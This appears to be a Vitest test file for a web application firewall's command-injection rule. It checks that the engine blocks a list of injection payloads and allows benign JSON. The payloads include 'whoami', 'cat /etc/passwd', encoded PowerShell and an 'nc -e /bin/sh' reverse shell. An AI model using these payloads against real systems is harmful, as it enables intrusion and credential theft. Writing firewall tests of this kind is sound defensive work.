import { describe, expect, it } from 'vitest';
import { loadConfigFromObject } from '../../src/config/loader.js';
import { WafEngine } from '../../src/security/rules/index.js';

const CFG = loadConfigFromObject({
  upstreams: { app: { url: 'http://127.0.0.1:3000' } },
  routes: [{ name: 'app', pathPrefix: '/', upstream: 'app' }],
}).security;

function inspect(rawUrl: string, bodyText: string | null = null) {
  const headers: Record<string, string> = {
    host: 'app.example.com',
    'user-agent': 'Mozilla/5.0',
    ...(bodyText ? { 'content-type': 'application/json' } : {}),
  };
  return new WafEngine(CFG).inspect({
    method: bodyText ? 'POST' : 'GET',
    rawUrl,
    headers,
    rawHeaders: Object.entries(headers).flat(),
    clientIp: '198.51.100.13',
    bodyText,
    config: CFG,
  });
}

describe('Command injection rule', () => {
  it.each([
    ['/api/ping?host=127.0.0.1;whoami'],
    ['/api/ping?host=example.com%20%7C%20ls%20-la'],
    ['/api/ping?host=example.com%26%26cat%20/etc/passwd'],
    ['/api/search?q=$(whoami)'],
    ['/api/search?q=`id`'],
    ['/api/run?bin=/bin/bash'],
    ['/api/run?cmd=powershell%20-EncodedCommand%20SQBFAFgA'],
    ['/api/run?cmd=nc%20-e%20/bin/sh%2010.0.0.1%204444'],
    ['/api/run?cmd=echo%20${IFS}hi'],
    ['/api/run?cmd=cmd.exe%20/c%20dir'],
    [`/api/search?b=${encodeURIComponent(Buffer.from('; whoami').toString('base64'))}`],
  ])('blocks command injection: %s', (url) => {
    const res = inspect(url);
    expect(res.blocked).toBe(true);
    expect(['command_injection', 'path_traversal']).toContain(res.primaryMatch?.category);
  });

  it('allows multi-line benign JSON prose', () => {
    const body = JSON.stringify({
      message: 'Hello team!\nid: 42\ntype: feature\nI need to find a good book and cat food.',
    });
    expect(inspect('/api/messages', body).blocked).toBe(false);
  });
});
